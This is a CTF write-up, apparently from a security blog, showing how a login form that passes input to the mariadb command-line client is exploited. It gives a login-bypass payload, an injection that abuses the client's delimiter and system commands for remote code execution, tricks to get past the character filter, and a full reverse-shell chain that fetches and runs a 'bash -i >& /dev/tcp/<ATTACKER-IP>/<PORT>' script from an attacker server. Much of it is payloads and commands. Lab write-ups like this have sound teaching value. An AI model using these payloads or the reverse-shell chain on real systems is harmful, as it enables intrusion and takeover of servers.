---
title: "SQL Injection Practice"
date: 2026-10-21 12:00:00 +0700
categories: [CTF Writeup, Web]
tags: [SQL Injection, MariaDB, RCE, CTF]
render_with_liquid: false
---

# SQL Injection Practice

> **Description:** SQL Injection attack exercise example.

**Goal:** get RCE through the SQL injection and read the real flag. Logging in as `admin` only shows a fake flag (the `/flag` route returns `FAKE_FLAG`), so that is not the real objective.

---

## The `query()` function

```python
def query(sql):
    data = []
    result = None

    try:
        result = subprocess.check_output(["mariadb", "-h" + DB_HOST, "-u" + DB_USER, "-p" + DB_PASSWORD, "-e", sql, "--batch", "--ssl=0", DB_NAME])
    except subprocess.CalledProcessError as e:
        raise Exception("Failed to execute query")

    result = result.decode("utf-8").splitlines()
    if len(result) == 0:
        return []

    columns = result[0].split("\t")

    for row in result[1:]:
        row = row.split("\t")
        if len(row) != len(columns):
            raise Exception("Invalid row")
        data.append({columns[i]: row[i] for i in range(len(columns))})

    return data
```

This function receives an argument, which is the sql query, then passes it to the execution function. The return value is a list of dictionaries, where each dictionary is one row (the key is the column's name, the value is its value).

---

## gate 0x01: The injection point (login bypass)

The query on the server:

```sql
SELECT username FROM users WHERE username = '{username}' AND password = '{password}'
```

The input filter:

```python
username = request.form['username']
password = request.form['password']

if not re.match(r"^[a-zA-Z0-9\\ \\-]+$", username):
	raise Exception("Invalid username or password")

if not re.match(r"^[a-zA-Z0-9\\ \\-]+$", password):
	raise Exception("Invalid username or password")
```

So we can only use some characters: uppercase and lowercase letters, digits, `\`, `-`, and space.

`username` and `password` are injected directly into the sql query, so we can log in as `admin` with a malicious payload. This only shows a fake flag at `/flag`, but it proves we control the query, and we reuse this injection point later for the RCE.

**Malicious payload**

| Field      | Value      |
| ---------- | ---------- |
| `username` | `\`        |
| `password` | `OR 1-- \` |

The query turns into:

![Screenshot 2026-11-29 at 18.49.07.png](/assets/img/sql-injection-practice/Screenshot%202026-11-29%20at%2018.49.07.png)

The `WHERE` clause is `True`, so this query will return all usernames in the `users` table. The `users` table initially has 2 accounts (admin, guest).

![Screenshot 2026-11-29 at 19.15.08.png](/assets/img/sql-injection-practice/Screenshot%202026-11-29%20at%2019.15.08.png)

```python
session['username'] = result[0]['username']
```

The session username is taken from the first row -> `username = admin`.

---

## gate 0x02: RCE via the mariadb client

Pay attention to the execution function on the server.

```python
subprocess.check_output(["mariadb", "-h" + DB_HOST, "-u" + DB_USER, "-p" + DB_PASSWORD, "-e", sql, "--batch", "--ssl=0", DB_NAME])
```

Reference: <https://mariadb.com/docs/server/clients-and-utilities/mariadb-client/mariadb-command-line-client#mariadb-commands>

In the mariadb client, there are some commands that can be run inside the client.

> **Note:** all text commands must be first on the line and end with a semicolon (`;`).

Examples:

![Screenshot 2026-11-29 at 19.17.27.png](/assets/img/sql-injection-practice/Screenshot%202026-11-29%20at%2019.17.27.png)

- `\c`: clears the input that comes before it.

In this challenge, we need to pay attention to `\d` and `!`.

These mariadb commands only work when they are first on the line and end with `;`. But we can't enter `;` in the input. Luckily, `\d` is a command that lets us change the statement delimiter.

![Screenshot 2026-11-29 at 19.24.19.png](/assets/img/sql-injection-practice/Screenshot%202026-11-29%20at%2019.24.19.png)

`system` allows us to run system commands.

![Screenshot 2026-11-29 at 19.26.24.png](/assets/img/sql-injection-practice/Screenshot%202026-11-29%20at%2019.26.24.png)

### Building the payload

Using these commands, we can build a malicious payload:

| Field      | Value                          |
| ---------- | ------------------------------ |
| `username` | `\`                            |
| `password` | `\d Z Zsystem whoamiZ-- \!`    |

![Screenshot 2026-11-29 at 19.35.47.png](/assets/img/sql-injection-practice/Screenshot%202026-11-29%20at%2019.35.47.png)

You must add the statement delimiter at the end.

> **Note:** the `password` (and `username`) must still pass the same character filter as above, so the system command I inject can only contain letters, digits, `\`, space and `-`. There is no `.` and no `/`.

### Reading the command output

We can't enter `/`, so we can't use `ls /` to read the flag's filename. So I decided to create a reverse shell to the server. Because `.` is not allowed either, I can't type a normal IP address, so I just need to [change my VPS's IP to an integer](https://www.browserling.com/tools/ip-to-dec).

To be able to get the output of the command, u have to print "username" first, then execute the command.

```plaintext
password = \d Z Zsystem echo usernameZsystem <YOUR-COMMAND>Z-- \
```

Then, base64-decode your session cookie to get the output. This works because the command output becomes `session['username']`, and the Flask session cookie is only signed (base64), not encrypted, so I can read it.

### Getting a reverse shell

**1. Install essential tools**

```plaintext
password = \d Z Zsystem apt upgrade -yZ-- \
```

```plaintext
password = \d Z Zsystem apt install -y netcat-traditionalZ-- \
```

I tried downloading `wget` and `curl`, but it didn't work (I dunno why :v).

```plaintext
password = \d Z Zsystem pip3 install httpie -qZ-- \'
```

**2. On our (attacker) server**

We can utilize a shell script in Linux.

```shell
echo 'whoami' > test
bash test
#Output: root
```

In this challenge, we can only use some special characters, which are not enough for a command that creates a reverse shell to the attacker's server. So I downloaded this file from our server.

First, you should create an empty folder, then `cd` into it. Create a file, then host a server.

```shell
echo 'bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1' > index.html
python3 -m http.server 80 # terminal 1
nc -lvnp <PORT>           # terminal 2
```

**3. Download the file onto the target**

Connect to our server, then download that file.

```plaintext
password = \d Z Zsystem http --ignore-stdin --output x <IP-CONVERTED-DECIMAL>-- \
```

U can observe the logs in the terminal that hosts the http server.

**4. Execute it**

```plaintext
password = \d Z Zsystem bash xZ-- \
```

The server will connect to ur server, then do whatever u want :3

![Screenshot 2026-11-29 at 21.58.40.png](/assets/img/sql-injection-practice/Screenshot%202026-11-29%20at%2021.58.40.png)

